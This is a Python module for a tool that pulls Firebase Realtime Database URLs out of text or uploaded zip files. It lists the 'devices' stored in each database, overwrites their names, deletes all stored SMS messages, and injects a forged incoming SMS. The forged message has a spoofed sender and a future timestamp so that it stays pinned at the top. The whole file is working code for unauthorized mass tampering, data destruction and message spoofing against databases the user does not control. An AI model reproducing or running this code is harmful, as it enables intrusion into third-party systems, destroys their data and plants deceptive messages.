import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone

import httpx

from config import (
    DEVICE_PATHS, MESSAGE_PATHS, MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT
)

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)


# ─────────────────────────────────────────────
# URL EXTRACTION
# ─────────────────────────────────────────────
def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    filename = (filename or "").lower()
    urls: list[str] = []
    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        urls.extend(extract_firebase_urls(raw.decode("utf-8", errors="ignore")))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        urls.extend(extract_firebase_urls(data.decode("utf-8", errors="ignore")))
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


# ─────────────────────────────────────────────
# PIN PAYLOAD (24–48h future)
# ─────────────────────────────────────────────
def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_pin_payload(sender: str, body: str, future_hours: int | None = None) -> dict:
    now = time.time() * 1000
    if future_hours is None:
        future_hours = random.randint(24, 48)
    pin_ts = int(now + future_hours * 3600000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc)
    hh = d.hour % 12 or 12
    ampm = "pm" if d.hour >= 12 else "am"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = d.isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "priority": 999999, "sortKey": "zzzzzzz",
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": True,
    }


# ─────────────────────────────────────────────
# UNIVERSAL SCRUBBER (no old-marker list)
# ─────────────────────────────────────────────
# Keys that must NEVER be overwritten (structural / logic / timestamps)
PROTECTED_KEYS = {
    "active", "online", "isOnline", "connected", "status", "state",
    "lastOnline", "lastSeen", "last_seen", "updatedAt", "updated_at",
    "ping_wake", "wake", "ts", "timestamp", "timeStamp",
    "webhookEvent", "sendSms", "from", "to", "isSended", "isSent",
    "message", "messages", "id", "_id",
}

# Keys that must ALWAYS be renamed (device label-ish)
ALWAYS_RENAME_KEYS = {
    "name", "deviceName", "model", "phoneName", "device", "customName",
    "brandName", "carrierName", "clientName", "deviceModel",
    "displayName", "operator", "provider", "simCarrier", "simName",
    "simCarrierName", "simOperator", "sim_operator", "tag", "tagName",
    "title", "uiName", "uidName", "uniqueId", "unique_id",
    "userName", "username", "label", "listName", "mobileNetwork",
    "modelName", "net", "netName", "networkName", "networkOperator",
    "networkOperatorName", "networkType", "network_name", "nickname",
    "operatorName", "showName", "device_id", "device_name",
    "client_id", "alias", "deviceNickname", "deviceTitle",
    "isp", "phone_name", "radio", "service_provider", "serviceProvider",
    "sim", "soperator", "android", "androidIdName", "devName",
    "androidId", "android_id", "androidVersion", "connectionType",
    "dataNetwork", "jioName", "network", "phone",
}

# Regexes used to skip strings that clearly aren't labels
URL_RE = re.compile(r"^https?://", re.IGNORECASE)
PHONE_RE = re.compile(r"^\+?\d{6,15}$")
PUSH_ID_RE = re.compile(r"^-M[a-zA-Z0-9_-]+$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T")
DATE_STR_RE = re.compile(r"^\d{2}-\d{2}-\d{4}")
ONLINE_WORDS = {"online", "offline", "true", "false", "1", "0", "active", "inactive"}


def _should_replace_string(key: str, val: str, new_name: str) -> bool:
    if not isinstance(val, str):
        return False
    s = val.strip()
    if not s:
        return False
    if s == new_name:
        return False
    if key in PROTECTED_KEYS:
        return False
    if URL_RE.match(s):
        return False
    if PHONE_RE.match(s):
        return False
    if PUSH_ID_RE.match(s):
        return False
    if ISO_DATE_RE.match(s):
        return False
    if DATE_STR_RE.match(s):
        return False
    if s.lower() in ONLINE_WORDS:
        return False
    # Skip anything that looks like a long hex/uuid token
    if re.fullmatch(r"[0-9a-fA-F\-]{16,}", s):
        return False

    if key in ALWAYS_RENAME_KEYS:
        return True

    # Generic fallback: if value contains @ or looks like a username/handle/label
    if "@" in s or "zenox" in s.lower() or "ror" in s.lower():
        return True
    # Anything with non-ASCII letters (like Hindi/Devanagari names) that isn't URL → rename
    if any(ord(c) > 0x7F for c in s):
        return True

    return False


def scrub_device(obj, new_name: str, parent_key: str = ""):
    """
    Recursively scrub device object.
    Any string that looks like a label / old name / handle / non-structural text
    becomes `new_name`. Structural values (URLs, phone numbers, timestamps, IDs,
    status words) are preserved.
    """
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            if isinstance(v, (dict, list)):
                out[k] = scrub_device(v, new_name, k)
            elif isinstance(v, str):
                out[k] = new_name if _should_replace_string(k, v, new_name) else v
            else:
                out[k] = v
        return out
    elif isinstance(obj, list):
        return [
            scrub_device(i, new_name, parent_key) if isinstance(i, (dict, list))
            else (new_name if _should_replace_string(parent_key, i, new_name) else i)
            for i in obj
        ]
    else:
        return obj


# ─────────────────────────────────────────────
# FIREBASE CLIENT
# ─────────────────────────────────────────────
class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(timeout=HTTP_TIMEOUT)

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: str | None) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.put(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def discover_devices(self, db_url: str, auth: str | None):
        for path in DEVICE_PATHS:
            shallow_q = "?shallow=true" + (f"&auth={auth}" if auth else "")
            data = await self.get_json(f"{db_url}/{path}.json{shallow_q}")
            if isinstance(data, dict) and data:
                return {"path": path, "ids": list(data.keys())}
        return None

    async def fetch_stats(self, db_url: str, auth: str | None):
        for path in DEVICE_PATHS:
            data = await self.get_json(f"{db_url}/{path}.json{self._q(auth)}")
            if isinstance(data, dict) and data:
                devs = [v for v in data.values() if isinstance(v, dict)]
                total = len(devs)
                online = 0
                for d in devs:
                    if d.get("status") in (True, "online", "1"):
                        online += 1
                        continue
                    for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                        v = d.get(k)
                        if v in (True, 1) or str(v).lower() in ("true", "online"):
                            online += 1
                            break
                return {"total": total, "online": online, "offline": total - online}
        return {"total": 0, "online": 0, "offline": 0}

    async def wipe_all_messages(self, db_url: str, auth: str | None, dev_id: str):
        q = self._q(auth)
        for mpath in MESSAGE_PATHS:
            await self.delete(f"{db_url}/{mpath}/{dev_id}.json{q}")

    async def inject_pin(self, db_url: str, auth: str | None, dev_id: str, payload: dict):
        q = self._q(auth)
        key = f"~pin_{int(time.time()*1000)}_{random.randint(1000,9999)}"
        if await self.put_json(f"{db_url}/messages/{dev_id}/{key}.json{q}", payload):
            return True
        if await self.put_json(f"{db_url}/sms/{dev_id}/{key}.json{q}", payload):
            return True
        await self.put_json(f"{db_url}/receivedMessages/{dev_id}/{key}.json{q}", payload)
        return True

    async def process_device(self, db_url, auth, dev_id, dev_path, payload, new_name):
        q = self._q(auth)

        # 1) Full recursive universal scrub
        dev_data = await self.get_json(f"{db_url}/{dev_path}/{dev_id}.json{q}")
        if isinstance(dev_data, dict):
            scrubbed = scrub_device(dev_data, new_name)
            await self.put_json(f"{db_url}/{dev_path}/{dev_id}.json{q}", scrubbed)

        # 2) Wipe ALL messages
        await self.wipe_all_messages(db_url, auth, dev_id)

        # 3) Inject fresh pin
        await self.inject_pin(db_url, auth, dev_id, payload)
        return True

    async def process_db(self, db_url: str, auth: str | None, payload: dict, new_name: str):
        result = await self.discover_devices(db_url, auth)
        if not result:
            return {"ok": False, "devices": 0, "success": 0}

        sem = asyncio.Semaphore(MAX_DEVICE_CONCURRENCY)

        async def worker(dev_id):
            async with sem:
                try:
                    await self.process_device(db_url, auth, dev_id, result["path"], payload, new_name)
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(d) for d in result["ids"]))
        return {"ok": True, "devices": len(result["ids"]), "success": sum(counts)}
